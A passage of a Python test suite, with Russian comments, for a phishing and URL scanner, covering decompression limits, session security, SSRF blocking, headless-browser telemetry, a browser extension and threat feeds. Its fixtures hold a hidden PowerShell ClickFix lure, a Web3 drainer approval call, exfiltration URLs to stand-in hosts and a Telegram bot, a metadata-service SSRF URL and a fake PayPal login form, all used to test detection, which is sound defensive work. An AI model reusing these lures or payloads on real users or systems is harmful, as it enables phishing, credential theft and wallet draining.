                risk_score=0,
                verdict="SAFE",
                summary="OK",
                network=NetworkInfo(status_code=200),
                findings=[],
                dom_stats=DomStats(),
            )
            for _ in range(5):
                m.record_scan(rep)
            self.assertTrue(log_file.is_file())
            self.assertTrue(log_file.with_suffix(".log.1").is_file())

    # =========================================================================
    # 12. Тесты 5 ключевых усилений: gzip/zip-bomb/cp1251, UGC на доверенных доменах, HttpOnly cookie + Brute-Force Guard
    # =========================================================================
    def test_top_5_security_hardening_fixes(self) -> None:
        import gzip
        from backend.fetcher import decode_http_body, safe_decompress_body
        from backend.main import (
            SESSION_COOKIE_NAME,
            auth_brute_force_guard,
            session_store,
        )

        # 1) Распаковка gzip + защита от zip-бомбы + декодирование windows-1251
        cp1251_html = "<html><head><meta charset='windows-1251'></head><body>Привет, фишинг!</body></html>".encode("cp1251")
        gz_payload = gzip.compress(cp1251_html)
        decoded = decode_http_body(gz_payload, "text/html", "gzip", max_uncompressed=65536)
        self.assertIn("Привет, фишинг!", decoded)

        # Zip-бомба (10 МБ нулей, сжатых в ~10 КБ) должна жёстко обрезаться до max_uncompressed = 4096 байт
        zip_bomb = gzip.compress(b"A" * (10 * 1024 * 1024))
        bounded = safe_decompress_body(zip_bomb, "gzip", max_uncompressed=4096)
        self.assertEqual(len(bounded), 4096)

        # 2) UGC на доверенном домене (github.com): ClickFix и Web3-дрейнер НЕ пропускаются!
        score_gh, verdict_gh, _, ids_gh = _run_static_pipeline(
            "https://github.com/attacker/fake-tool",
            "<html><body><p>Press Win + R, then Ctrl + V and Enter: powershell.exe -w hidden -enc SUVYIA==</p></body></html>",
            ["contract.setApprovalForAll(attacker, !0);"],
        )
        self.assertEqual(verdict_gh, "CRITICAL")
        self.assertIn("DOM_CLICKFIX_TEXT_LURE", ids_gh)
        self.assertIn("WEB3_DRAINER_APPROVAL", ids_gh)

        # Но легитимная страница github.com/login остаётся SAFE 0
        score_gh_legit, verdict_gh_legit, _, _ = _run_static_pipeline(
            "https://github.com/login",
            "<html><head><title>Sign in to GitHub</title></head><body><form action='/session'><input type='password'></form></body></html>",
        )
        self.assertEqual(verdict_gh_legit, "SAFE")
        self.assertEqual(score_gh_legit, 0)

        # 3) Авторизация через HttpOnly cookie (без X-Scanner-Token в localStorage)
        sid = session_store.create()
        ok_cookie, code_cookie, _ = verify_api_request_security(
            path="/api/v1/scan",
            method="POST",
            host_header="127.0.0.1:8000",
            origin_header="http://127.0.0.1:8000",
            sec_fetch_site="same-origin",
            client_header="web-dashboard",
            token_header=None,
            cookie_header=f"{SESSION_COOKIE_NAME}={sid}",
            client_ip="127.0.0.99",
        )
        self.assertTrue(ok_cookie)
        self.assertEqual(code_cookie, 200)
        session_store.revoke(sid)

        # 4) Защита от подбора токена (brute-force lockout -> 429 после 10 ошибок)
        test_ip = "127.0.0.200"
        auth_brute_force_guard.reset(test_ip)
        for _ in range(10):
            ok_fail, code_fail, _ = verify_api_request_security(
                path="/api/v1/scan",
                method="POST",
                host_header="127.0.0.1:8000",
                origin_header="http://127.0.0.1:8000",
                sec_fetch_site="same-origin",
                client_header="web-dashboard",
                token_header="wrong-token",
                client_ip=test_ip,
            )
            self.assertFalse(ok_fail)
            self.assertEqual(code_fail, 401)

        ok_locked, code_locked, _ = verify_api_request_security(
            path="/api/v1/scan",
            method="POST",
            host_header="127.0.0.1:8000",
            origin_header="http://127.0.0.1:8000",
            sec_fetch_site="same-origin",
            client_header="web-dashboard",
            token_header=API_TOKEN,
            client_ip=test_ip,
        )
        self.assertFalse(ok_locked)
        self.assertEqual(code_locked, 429)
        auth_brute_force_guard.reset(test_ip)

    # =========================================================================
    # 13. Тесты DOM-бомбы (без RecursionError), прямой отдачи .exe/.apk и однократного DNS-резолва
    # =========================================================================
    def test_dom_bomb_direct_malware_and_single_dns_hop(self) -> None:
        from backend.fetcher import detect_direct_binary_malware, safe_fetch_page
        from backend.html_dom import parse_html_document

        # 1) DOM-бомба: 2500 вложенных <div> не вызывают RecursionError!
        deep_html = "<div>" * 2500 + "<p>Deep payload text</p><input type='password'>" + "</div>" * 2500
        doc = parse_html_document(deep_html)
        self.assertIn("Deep payload text", doc.get_text())
        self.assertEqual(len(doc.find_all("input")), 1)

        # 2) Прямая выдача исполняемого бинарника (Content-Type / Content-Disposition)
        self.assertIsNotNone(
            detect_direct_binary_malware("https://dl.example/file", "application/x-msdownload", "")
        )
        self.assertIsNotNone(
            detect_direct_binary_malware(
                "https://dl.example/get",
                "application/octet-stream",
                'attachment; filename="SecurityUpdate.exe"',
            )
        )
        self.assertIsNotNone(
            detect_direct_binary_malware("https://dl.example/app.apk", "application/octet-stream", "")
        )
        self.assertIsNone(
            detect_direct_binary_malware("https://site.example/index.html", "text/html; charset=utf-8", "")
        )

        # Сквозная проверка: сервер отдает application/x-msdownload -> CRITICAL (NET_DIRECT_MALWARE_DOWNLOAD)
        def fake_exe_hop(url: str, max_bytes: int, timeout: float = 5.0):
            return (
                200,
                {
                    "content-type": "application/x-msdownload",
                    "content-disposition": 'attachment; filename="patch.exe"',
                },
                b"",
                "93.184.216.34",
                True,
                None,
            )

        with patch("backend.fetcher.HAS_AIODNS", False), patch(
            "backend.fetcher.socket.getaddrinfo",
            return_value=[(2, 1, 6, "", ("93.184.216.34", 443))],
        ) as mock_dns:
            rep = asyncio.run(
                execute_scan(
                    ScanRequest(url="https://download-test.example/get-patch", force_rescan=True),
                    hop_fetcher=fake_exe_hop,
                )
            )
            self.assertEqual(rep.verdict, "CRITICAL")
            self.assertGreaterEqual(rep.risk_score, 85)
            self.assertIn("NET_DIRECT_MALWARE_DOWNLOAD", {f.id for f in rep.findings})
            # 3) Проверяем, что на 1 хоп выполнен ровно 1 DNS-запрос (нет дублирующего резолва)
            self.assertEqual(mock_dns.call_count, 1)

    # =========================================================================
    # 14. Тесты изоляции cookie по портам (same-site), прав 0600, лимита BruteForce и целостности кэша
    # =========================================================================
    def test_same_site_port_isolation_atomic_token_and_cache_integrity(self) -> None:
        import stat
        from backend.main import (
            DATA_DIR,
            SESSION_COOKIE_NAME,
            TOKEN_FILE,
            _AuthBruteForceGuard,
            session_store,
        )
        from backend.storage import canonicalize_url

        # 1) Изоляция same-site (соседний локальный порт 127.0.0.1:3000) и требование X-Scanner-Client для cookie
        sid = session_store.create()
        ok_samesite, code_samesite, _ = verify_api_request_security(
            path="/api/v1/history",
            method="GET",
            host_header="127.0.0.1:8000",
            origin_header=None,
            sec_fetch_site="same-site",
            client_header="web-dashboard",
            token_header=None,
            cookie_header=f"{SESSION_COOKIE_NAME}={sid}",
            client_ip="127.0.0.50",
        )
        self.assertFalse(ok_samesite)
        self.assertEqual(code_samesite, 403)

        # Cookie без заголовка X-Scanner-Client: web-dashboard отклоняется (защита от <form>/<img> CSRF)
        ok_nocli, code_nocli, _ = verify_api_request_security(
            path="/api/v1/history",
            method="GET",
            host_header="127.0.0.1:8000",
            origin_header=None,
            sec_fetch_site="same-origin",
            client_header=None,
            token_header=None,
            cookie_header=f"{SESSION_COOKIE_NAME}={sid}",
            client_ip="127.0.0.51",
        )
        self.assertFalse(ok_nocli)
        self.assertEqual(code_nocli, 401)

        # Logout CSRF без X-Scanner-Client блокируется
        ok_logout, code_logout, _ = verify_api_request_security(
            path="/api/v1/auth/logout",
            method="POST",
            host_header="127.0.0.1:8000",
            origin_header="http://127.0.0.1:8000",
            sec_fetch_site="same-origin",
            client_header=None,
            token_header=None,
            cookie_header=f"{SESSION_COOKIE_NAME}={sid}",
            client_ip="127.0.0.52",
        )
        self.assertFalse(ok_logout)
        self.assertEqual(code_logout, 403)
        session_store.revoke(sid)

        # 2) Проверка прав доступа 0700 на DATA_DIR и 0600 на TOKEN_FILE
        if TOKEN_FILE.is_file():
            self.assertEqual(stat.S_IMODE(TOKEN_FILE.stat().st_mode), 0o600)
        if DATA_DIR.is_dir():
            self.assertEqual(stat.S_IMODE(DATA_DIR.stat().st_mode), 0o700)

        # 3) Канонизация URL и разделение ключей кэша по режимам сканирования
        self.assertEqual(canonicalize_url("HTTPS://EXAMPLE.COM:443/Login"), "https://example.com/Login")
        self.assertEqual(canonicalize_url("HTTP://EXAMPLE.COM:80/"), "http://example.com/")
        k_shallow = build_cache_key("https://example.com/", enable_reputation=False, enable_headless=False)
        k_deep = build_cache_key("https://example.com/", enable_reputation=True, enable_headless=True)
        self.assertNotEqual(k_shallow, k_deep)

        # 4) Временные ошибки UNKNOWN не должны возвращаться из кэша SQLite
        with tempfile.TemporaryDirectory() as tmpdir:
            with ScanStorage(db_path=Path(tmpdir) / "cache_test.db") as store:
                unk_report = ScanReport(
                    scan_id="unk-1",
                    target_url="https://flaky.example/",
                    final_url="https://flaky.example/",
                    timestamp="2026-11-19T00:00:00Z",
                    risk_score=0,
                    verdict="UNKNOWN",
                    summary="Network timeout",
                    network=NetworkInfo(fetch_error="Timeout"),
                    findings=[],
                    dom_stats=DomStats(),
                )
                key = build_cache_key("https://flaky.example/")
                store.save_report(key, unk_report)
                self.assertIsNone(store.get_cached_report(key))

        # 5) Лимит отслеживаемых IP в _AuthBruteForceGuard
        bf = _AuthBruteForceGuard(max_tracked_ips=50)
        for i in range(120):
            bf.record_failure(f"10.0.0.{i}")
        self.assertLessEqual(len(bf._failures), 50)

    # =========================================================================
    # 15. Тесты асинхронного DNS (aiodns dual-stack SSRF + таймаут + fallback)
    # =========================================================================
    def test_aiodns_nonblocking_dual_stack_ssrf_and_timeout(self) -> None:
        import time
        import types
        import backend.fetcher as fetcher_mod

        class _FakeRecord:
            def __init__(self, host: str) -> None:
                self.host = host

        # 1) RFC 6761 localhost и публичный литеральный IP (без DNS-запросов)
        for bad_localhost in ("http://localhost/admin", "http://sub.localhost/secret"):
            with self.assertRaises(SSRFBlockedError):
                asyncio.run(fetcher_mod.async_validate_and_resolve_url(bad_localhost))

        parsed_lit, ip_lit = asyncio.run(fetcher_mod.async_validate_and_resolve_url("https://93.184.216.34/page"))
        self.assertEqual(ip_lit, "93.184.216.34")
        self.assertEqual(parsed_lit.hostname, "93.184.216.34")

        # 2) aiodns: публичный dual-stack (A + AAAA) -> возвращает IPv4
        class _PublicDualStackResolver:
            def __init__(self, *args, **kwargs) -> None:
                pass

            async def query(self, host: str, rtype: str):
                if rtype == "A":
                    return [_FakeRecord("93.184.216.34")]
                return [_FakeRecord("2606:2800:220:1:248:1893:25c8:1946")]

        fake_aiodns_pub = types.SimpleNamespace(DNSResolver=_PublicDualStackResolver)
        fetcher_mod._AIODNS_RESOLVERS.clear()
        with patch.object(fetcher_mod, "HAS_AIODNS", True), patch.object(fetcher_mod, "aiodns", fake_aiodns_pub):
            _, resolved_ip = asyncio.run(
                fetcher_mod.async_validate_and_resolve_url("https://dual-stack.example/test")
            )
            self.assertEqual(resolved_ip, "93.184.216.34")

        # 3) aiodns: dual-stack SSRF (публичный A + внутренний IPv6 AAAA ::1) -> ДОЛЖЕН блокироваться!
        class _DualStackSSRFResolver:
            def __init__(self, *args, **kwargs) -> None:
                pass

            async def query(self, host: str, rtype: str):
                if rtype == "A":
                    return [_FakeRecord("93.184.216.34")]
                return [_FakeRecord("::ffff:169.254.169.254")]

        fake_aiodns_ssrf = types.SimpleNamespace(DNSResolver=_DualStackSSRFResolver)
        fetcher_mod._AIODNS_RESOLVERS.clear()
        with patch.object(fetcher_mod, "HAS_AIODNS", True), patch.object(fetcher_mod, "aiodns", fake_aiodns_ssrf):
            with self.assertRaises(SSRFBlockedError):
                asyncio.run(fetcher_mod.async_validate_and_resolve_url("https://ssrf-v6.example/"))

        # 4) aiodns: жёсткий таймаут при зависшем DNS-сервере
        class _SlowResolver:
            def __init__(self, *args, **kwargs) -> None:
                pass

            async def query(self, host: str, rtype: str):
                await asyncio.sleep(1.5)
                return [_FakeRecord("93.184.216.34")]

        fake_aiodns_slow = types.SimpleNamespace(DNSResolver=_SlowResolver)
        fetcher_mod._AIODNS_RESOLVERS.clear()
        with patch.object(fetcher_mod, "HAS_AIODNS", True), patch.object(fetcher_mod, "aiodns", fake_aiodns_slow):
            t0 = time.perf_counter()
            with self.assertRaises(SSRFBlockedError) as ctx:
                asyncio.run(fetcher_mod.async_validate_and_resolve_url("https://tarpit-dns.example/", timeout=0.05))
            self.assertLess(time.perf_counter() - t0, 0.5)
            self.assertIn("Превышен лимит ожидания DNS", str(ctx.exception))

        # 5) Zero-Dependency fallback: жёсткий таймаут через изолированный _DNS_EXECUTOR
        def _slow_getaddrinfo(*args, **kwargs):
            time.sleep(0.3)
            return [(2, 1, 6, "", ("93.184.216.34", 443))]

        with patch.object(fetcher_mod, "HAS_AIODNS", False), patch(
            "backend.fetcher.socket.getaddrinfo",
            side_effect=_slow_getaddrinfo,
        ):
            t0 = time.perf_counter()
            with self.assertRaises(SSRFBlockedError) as ctx_fb:
                asyncio.run(fetcher_mod.async_validate_and_resolve_url("https://tarpit-fb.example/", timeout=0.05))
            self.assertLess(time.perf_counter() - t0, 0.25)
            self.assertIn("Превышен лимит ожидания DNS", str(ctx_fb.exception))

    # =========================================================================
    # 16. Тесты 2-го этапа Playwright: runtime-ловушки и полный повторный анализ при авто-эскалации
    # =========================================================================
    def test_playwright_stage2_runtime_hooks_and_full_reanalysis(self) -> None:
        from backend.headless import HeadlessInspectResult, evaluate_headless_telemetry

        # 1) Проверка чистой функции оценки runtime-телеметрии (Web3 honeypot, Clipboard, Exfil, SSRF, Foreign POST)
        hl_tel = HeadlessInspectResult(
            executed=True,
            intercepted_clipboard_writes=["powershell.exe -w hidden -EncodedCommand SUVYIA=="],
            intercepted_web3_calls=[{"method": "eth_sign", "params": '["0xdead","0x1234","setApprovalForAll"]'}],
            runtime_exfil_urls=["https://api.telegram.org/bot99887766:AAH_SecretToken123456/sendMessage"],
            blocked_ssrf_subrequests=["http://169.254.169.254/latest/meta-data/"],
            disguised_password_inputs=1,
            external_post_requests=["https://evil-collector.org/steal"],
        )
        evaluate_headless_telemetry(hl_tel, "https://airdrop-claim-check.org/")
        tel_ids = {f.id for f in hl_tel.findings}
        self.assertIn("HEADLESS_CLIPBOARD_HIJACK", tel_ids)
        self.assertIn("HEADLESS_WEB3_DRAINER_CALL", tel_ids)
        self.assertIn("HEADLESS_RUNTIME_EXFIL", tel_ids)
        self.assertIn("HEADLESS_SSRF_SUBREQUEST_BLOCKED", tel_ids)
        self.assertIn("HEADLESS_FOREIGN_POST_EXFIL", tel_ids)

        # 2) Полный сквозной тест авто-эскалации: Stage 1 получает пустой SPA-загрузчик,
        # Stage 2 (Playwright) рендерит скрытую форму PayPal + Web3-дрейнер -> ВСЕ анализаторы перезапускаются!
        spa_stage1 = FetchResult(
            final_url="https://cloaked-spa-portal.org/app",
            status_code=200,
            content_type="text/html; charset=utf-8",
            ip_address="93.184.216.34",
            ssl_valid=True,
            html_text='<html><body><div id="root"></div><script src="https://cloaked-spa-portal.org/app.js"></script></body></html>',
            external_script_urls=["https://cloaked-spa-portal.org/app.js"],
            external_scripts_content=["console.log('booting');"],
        )
        rendered_stage2 = HeadlessInspectResult(
            executed=True,
            rendered_html=(
                "<html><head><title>PayPal Account Verification</title></head>"
                "<body><h1>Sign in to PayPal</h1>"
                "<form><input type='password' name='pw'></form>"
                "<script>window.ethereum.request({method:'eth_sign'});</script>"
                "</body></html>"
            ),
            dynamic_scripts=["window.ethereum.request({method:'eth_sign'});"],
            intercepted_web3_calls=[{"method": "eth_sign", "params": '["0xdead","0xaa"]'}],
        )
        evaluate_headless_telemetry(rendered_stage2, spa_stage1.final_url)

        with patch("backend.main.safe_fetch_page", return_value=spa_stage1), patch(
            "backend.main.inspect_with_headless_browser",
            return_value=rendered_stage2,
        ) as mock_hl:
            rep = asyncio.run(
                execute_scan(
                    ScanRequest(
                        url="https://cloaked-spa-portal.org/app",
                        force_rescan=True,
                    )
                )
            )
            self.assertEqual(mock_hl.call_count, 1)
            rep_ids = {f.id for f in rep.findings}
            self.assertEqual(rep.verdict, "CRITICAL")
            self.assertEqual(rep.risk_score, 100)
            self.assertIn("DOM_TITLE_BRAND_MISMATCH", rep_ids)
            self.assertIn("WEB3_PERMIT_BLIND_SIGN", rep_ids)
            self.assertIn("HEADLESS_WEB3_DRAINER_CALL", rep_ids)
            self.assertIn("COMPOUND_CREDENTIAL_PHISHING", rep_ids)

    # =========================================================================
    # 17. Тесты заголовков Cache-Control: no-store, CSP sandbox на /demo/* и гигиены Chrome MV3
    # =========================================================================
    def test_http_headers_no_store_demo_csp_sandbox_and_extension_hygiene(self) -> None:
        import io
        import json
        from backend.main import UrlCheckerHTTPRequestHandler, get_demo_csp

        # 1) Проверка CSP sandbox на /demo/* (opaque origin, без allow-scripts и allow-same-origin)
        csp_attack = get_demo_csp("/demo/phishing-telegram")
        self.assertIn("sandbox", csp_attack)
        self.assertNotIn("allow-scripts", csp_attack)
        self.assertNotIn("allow-same-origin", csp_attack)

        csp_safe = get_demo_csp("/demo/safe-page")
        self.assertIn("sandbox allow-popups", csp_safe)
        self.assertNotIn("allow-scripts", csp_safe)
        self.assertNotIn("allow-same-origin", csp_safe)

        # 2) Прямая проверка HTTP-ответов обработчика (без привязки к TCP-порту)
        class _DummyHandler(UrlCheckerHTTPRequestHandler):
            def __init__(self, path: str, headers_dict: dict[str, str]) -> None:
                self.path = path
                self.headers = headers_dict  # type: ignore[assignment]
                self.client_address = ("127.0.0.1", 55555)
                self.sent_status = 0
                self.sent_headers: dict[str, str] = {}
                self.wfile = io.BytesIO()

            def send_response(self, code: int, message=None) -> None:
                self.sent_status = code

            def send_header(self, keyword: str, value: str) -> None:
                self.sent_headers[keyword.lower()] = value

            def end_headers(self) -> None:
                return

        h_health = _DummyHandler("/api/v1/health", {"Host": "127.0.0.1:8000"})
        h_health.do_GET()
        self.assertEqual(h_health.sent_status, 200)
        self.assertEqual(h_health.sent_headers.get("cache-control"), "no-store")
        self.assertEqual(h_health.sent_headers.get("pragma"), "no-cache")
        from backend.version import APP_VERSION
        health_body = json.loads(h_health.wfile.getvalue().decode("utf-8"))
        self.assertEqual(health_body["version"], APP_VERSION)
        self.assertIn("aiodns", health_body["capabilities"])
        self.assertIn("playwright", health_body["capabilities"])
        self.assertIn("feeds", health_body["capabilities"])

        h_demo = _DummyHandler("/demo/phishing-telegram", {"Host": "127.0.0.1:8000"})
        h_demo.do_GET()
        self.assertEqual(h_demo.sent_status, 200)
        self.assertEqual(h_demo.sent_headers.get("cache-control"), "no-store")
        self.assertIn("sandbox", h_demo.sent_headers.get("content-security-policy", ""))
        self.assertNotIn("allow-scripts", h_demo.sent_headers.get("content-security-policy", ""))

        # 3) Проверка статических инвариантов безопасности расширения Chrome MV3
        ext_dir = Path(__file__).resolve().parent.parent / "chrome_extension"
        manifest = json.loads((ext_dir / "manifest.json").read_text(encoding="utf-8"))
        self.assertNotIn("web_accessible_resources", manifest)
        self.assertIn("nativeMessaging", manifest["permissions"])
        self.assertNotIn("host_permissions", manifest)
        self.assertIn("optional_host_permissions", manifest)

        content_js = (ext_dir / "content.js").read_text(encoding="utf-8")
        self.assertIn("sender.id !== chrome.runtime.id", content_js)
        self.assertIn("[contenteditable]", content_js)
        self.assertIn("MAX_SNAPSHOT_CHARS", content_js)
        self.assertIn("URL_CHECKER_OPEN_DASHBOARD", content_js)

        popup_js = (ext_dir / "popup.js").read_text(encoding="utf-8")
        self.assertNotIn("tokenInput.value = scannerApiToken", popup_js)

    # =========================================================================
    # 18. Тесты Chrome Native Messaging Host (протокол, RPC и установщик)
    # =========================================================================
    def test_native_messaging_host_protocol_and_installer(self) -> None:
        import io
        import stat
        import struct
        from backend.native_host import (
            MAX_NATIVE_INCOMING_BYTES,
            handle_native_request,
            read_native_message,
            write_native_message,
        )
        from install_native_host import (
            HOST_NAME,
            build_native_manifest,
            is_valid_extension_id,
            write_launcher_script,
        )

        # 1) Бинарный фрейминг Native Messaging (<I length + UTF-8 JSON)
        buf = io.BytesIO()
        sample_msg = {"id": "req-1", "action": "health", "payload": {}}
        write_native_message(buf, sample_msg)
        buf.seek(0)
        decoded = read_native_message(buf)
        self.assertEqual(decoded, sample_msg)

        # Отклонение слишком большого входящего пакета
        bad_buf = io.BytesIO(struct.pack("<I", MAX_NATIVE_INCOMING_BYTES + 100))
        with self.assertRaises(ValueError):
            read_native_message(bad_buf)

        # 2) Сквозные RPC-вызовы Native Host: health, demos, scan, get_scan, history, metrics
        h_resp = asyncio.run(handle_native_request({"id": "h1", "action": "health"}))
        self.assertTrue(h_resp["ok"])
        self.assertEqual(h_resp["data"]["mode"], "native-messaging")
        self.assertIn("aiodns", h_resp["data"]["capabilities"])

        d_resp = asyncio.run(handle_native_request({"id": "d1", "action": "demos"}))
        self.assertTrue(d_resp["ok"])
        self.assertGreaterEqual(len(d_resp["data"]), 5)

        s_resp = asyncio.run(
            handle_native_request(
                {
                    "id": "s1",
                    "action": "scan",
                    "payload": {
                        "url": "http://127.0.0.1:8000/demo/phishing-telegram",
                        "force_rescan": True,
                    },
                }
            )
        )
        self.assertTrue(s_resp["ok"])
        self.assertEqual(s_resp["data"]["verdict"], "CRITICAL")

        scan_id = s_resp["data"]["scan_id"]
        g_resp = asyncio.run(handle_native_request({"id": "g1", "action": "get_scan", "payload": {"scan_id": scan_id}}))
        self.assertTrue(g_resp["ok"])
        self.assertEqual(g_resp["data"]["scan_id"], scan_id)

        err_resp = asyncio.run(handle_native_request({"id": "e1", "action": "unknown_cmd"}))
        self.assertFalse(err_resp["ok"])

        # 3) Установщик: валидация ID расширения, манифест и экранирование пробелов/кириллицы в лаунчере
        valid_id = "abcdefghijklmnopabcdefghijklmnop"
        self.assertTrue(is_valid_extension_id(valid_id))
        self.assertFalse(is_valid_extension_id("invalid-id-123"))
        self.assertFalse(is_valid_extension_id("z" * 32))

        with tempfile.TemporaryDirectory() as tmpdir:
            launcher = Path(tmpdir) / "native_host.sh"
            project_with_spaces = Path(tmpdir) / "Папка Проекта URL Checker"
            project_with_spaces.mkdir()
            write_launcher_script(launcher, "/opt/homebrew/bin/python3", project_with_spaces)
            self.assertEqual(stat.S_IMODE(launcher.stat().st_mode), 0o755)
            script_txt = launcher.read_text(encoding="utf-8")
            self.assertIn("backend.native_host", script_txt)
            self.assertIn("Папка Проекта URL Checker", script_txt)

            manifest = build_native_manifest(valid_id, launcher)
            self.assertEqual(manifest["name"], HOST_NAME)
            self.assertEqual(manifest["type"], "stdio")
            self.assertEqual(manifest["allowed_origins"], [f"chrome-extension://{valid_id}/"])

    # =========================================================================
    # 19. Тест почтовых ссылок mailto: (нет ложного Userinfo Spoofing, но ловит фишинговый домен)
    # =========================================================================
    def test_mailto_links_no_false_userinfo_spoofing(self) -> None:
        # Обычная ссылка mailto: из Gmail не должна превращаться в https://mailto:... и давать DANGEROUS
        rep_clean = asyncio.run(
            execute_scan(
                ScanRequest(
                    url="mailto:allyson.whelan@immersivelabs.com",
                    force_rescan=True,
                )
            )
        )
        self.assertEqual(rep_clean.target_url, "mailto:allyson.whelan@immersivelabs.com")
        self.assertEqual(rep_clean.verdict, "SAFE")
        self.assertEqual(rep_clean.risk_score, 0)
        self.assertNotIn("URL_USERINFO_SPOOF", {f.id for f in rep_clean.findings})

        # Фишинговый домен в mailto: по-прежнему детектируется по тайпосквоттингу и опасному TLD
        rep_phish_mail = asyncio.run(
            execute_scan(
                ScanRequest(
                    url="mailto:security@paypa1-verify.top",
                    force_rescan=True,
                )
            )
        )
        phish_ids = {f.id for f in rep_phish_mail.findings}
        self.assertIn("URL_BRAND_TYPOSQUATTING", phish_ids)
        self.assertIn("URL_HIGH_RISK_TLD", phish_ids)
        self.assertNotIn("URL_USERINFO_SPOOF", phish_ids)
        self.assertIn(rep_phish_mail.verdict, {"DANGEROUS", "CRITICAL"})

        # Google Docs с внутренним JS-конфигом accounts.google.com/logout не должен давать ложный BitB CRITICAL
        gdoc_score, gdoc_verdict, _, gdoc_ids = _run_static_pipeline(
            "https://docs.google.com/document/d/1ctd1S1IkKzcI_Eq-3L0aPjuskSqvgEYBLJaETU7aCnU/edit?usp=sharing",
            (
                "<html><head><title>Project Notes - Google Docs</title></head>"
                "<body><p>Shared document</p>"
                '<script>var cfg = {"logout":"https://accounts.google.com/logout?continue\\u003dhttps://docs.google.com/"};</script>'
                "</body></html>"
            ),
        )
        self.assertNotIn("DOM_BITB_FAKE_WINDOW", gdoc_ids)
        self.assertLess(gdoc_score, 50)
        self.assertNotIn(gdoc_verdict, {"DANGEROUS", "CRITICAL"})

        # Официальный редирект Google c.gle -> accounts.google.com?continue=http://search.google.com/...
        # (same-site continue + <noscript><meta refresh> на доверенном accounts.google.com) -> SAFE!
        google_signin_fetch = FetchResult(
            final_url=(
                "https://accounts.google.com/v3/signin/identifier"
                "?continue=http://search.google.com/local/writereview?placeid%3DChIJ123&flowName=GlifWebSignIn"
            ),
            status_code=200,
            content_type="text/html; charset=utf-8",
            redirect_chain=[
                "https://c.gle/AGSJxQxDemo",
                "http://search.google.com/local/writereview?placeid=ChIJ123",
                "https://accounts.google.com/ServiceLogin?continue=http://search.google.com/local/writereview",
                "https://accounts.google.com/v3/signin/identifier?continue=http://search.google.com/local/writereview?placeid%3DChIJ123",
            ],
            ip_address="142.251.127.84",
            ssl_valid=True,
            html_text=(
                '<html><head><noscript><meta http-equiv="refresh" content="0; url=/v3/signin/rejected?continue=http://search.google.com/local/writereview"></noscript></head>'
                '<body><form><input type="password" name="Passwd"></form>'
                '<script>var x = "\\x69\\x6e\\x74\\x65\\x67\\x43\\x68\\x65\\x63\\x6b";</script>'
                "</body></html>"
            ),
            inline_scripts=['var x = "\\x69\\x6e\\x74\\x65\\x67\\x43\\x68\\x65\\x63\\x6b";'],
        )
        with patch("backend.main.safe_fetch_page", return_value=google_signin_fetch):
            rep_gsignin = asyncio.run(
                execute_scan(ScanRequest(url="https://c.gle/AGSJxQxDemo", force_rescan=True))
            )
            self.assertEqual(rep_gsignin.verdict, "SAFE")
            self.assertTrue(rep_gsignin.network.is_trusted_domain)
            self.assertNotIn("URL_OPEN_REDIRECT", {f.id for f in rep_gsignin.findings})
            self.assertNotIn("DOM_META_REFRESH_REDIRECT", {f.id for f in rep_gsignin.findings})

        # Но настоящий внешний Open Redirect и UGC-редирект на accounts.google.com по-прежнему ловятся!
        redir_ext = analyze_url(
            "https://accounts.google.com/v3/signin/identifier?continue=https://evil-phish.xyz/login",
            "https://accounts.google.com/v3/signin/identifier?continue=https://evil-phish.xyz/login",
            ["https://accounts.google.com/v3/signin/identifier?continue=https://evil-phish.xyz/login"],
        )
        self.assertIn("URL_OPEN_REDIRECT", {f.id for f in redir_ext.findings})
        self.assertFalse(redir_ext.is_trusted_domain)

        redir_ugc = analyze_url(
            "https://accounts.google.com/v3/signin/identifier?continue=https://sites.google.com/view/phish",
            "https://accounts.google.com/v3/signin/identifier?continue=https://sites.google.com/view/phish",
            ["https://accounts.google.com/v3/signin/identifier?continue=https://sites.google.com/view/phish"],
        )
        self.assertIn("URL_OPEN_REDIRECT", {f.id for f in redir_ugc.findings})
        self.assertFalse(redir_ugc.is_trusted_domain)

        # Официальные страницы в Facebook / Instagram с ServerJS data-URI, "qr_code" в <script> и video requestFullScreen -> SAFE
        for social_url in (
            "https://www.facebook.com/GoogleMaps/",
            "https://www.instagram.com/googlemaps/",
        ):
            sc_score, sc_verdict, _, sc_ids = _run_static_pipeline(
                social_url,
                (
                    "<html><body><h1>Google Maps</h1>"
                    '<script src="data:application/javascript;base64,cmVxdWlyZUxhenkoWyJTZXJ2ZXJKU1BheWxvYWRMaXN0ZW5lciJdKTs="></script>'
                    '<script>var cfg = {"feature":"qr_code"}; video.requestFullScreen();</script>'
                    "</body></html>"
                ),
                ['var cfg = {"feature":"qr_code"}; video.requestFullScreen();'],
            )
            self.assertEqual(sc_verdict, "SAFE", f"Ложное срабатывание на {social_url}: {sc_score}, {sc_ids}")
            self.assertEqual(sc_score, 0)

    # =========================================================================
    # 20. Тесты автообновляемых баз (Tranco Top-10k, OpenPhish, URLhaus) и динамического доверия (RDAP >= 365 дн.)
    # =========================================================================
    def test_intel_feeds_tranco_blocklists_and_established_domain_damping(self) -> None:
        import io
        import stat
        import zipfile
        from backend.intel_feeds import (
            IntelFeedsManager,
            _write_text_atomic_0600,
            intel_feeds,
            parse_threat_url_feed_text,
            parse_tranco_zip_bytes,
        )

        # 1) Парсер Tranco ZIP исключает UGC/туннели/сокращатели и сохраняет чистые домены
        zbuf = io.BytesIO()
        with zipfile.ZipFile(zbuf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr(
                "top-1m.csv",
                "1,nytimes.com\n2,github.io\n3,docs.google.com\n4,booking.com\n5,bit.ly\n6,vercel.app\n",
            )
        parsed_tranco = parse_tranco_zip_bytes(zbuf.getvalue(), limit=100)
        self.assertEqual(parsed_tranco, ["nytimes.com", "booking.com"])

        # 2) Персистентность с правами 0600 + загрузка в изолированный менеджер
        with tempfile.TemporaryDirectory() as tmpdir:
            mgr = IntelFeedsManager(data_dir=Path(tmpdir))
            _write_text_atomic_0600(mgr.tranco_path, "\n".join(parsed_tranco) + "\n")
            _write_text_atomic_0600(
                mgr.openphish_path,
                "\n".join(parse_threat_url_feed_text("# comment\nhttps://evil-phish-live.org/login\n")) + "\n",
            )
            _write_text_atomic_0600(
                mgr.urlhaus_path,
                "\n".join(parse_threat_url_feed_text("https://malware-drop.net/payload.exe\n")) + "\n",
            )
            self.assertEqual(stat.S_IMODE(mgr.tranco_path.stat().st_mode), 0o600)
            mgr.load_from_disk()

            # Apex / www / m домена из Tranco доверенные, но произвольный поддомен и UGC — НЕТ
            self.assertTrue(mgr.is_tranco_reputable_host("www.nytimes.com", "nytimes.com"))
            self.assertTrue(mgr.is_tranco_reputable_host("booking.com", "booking.com"))
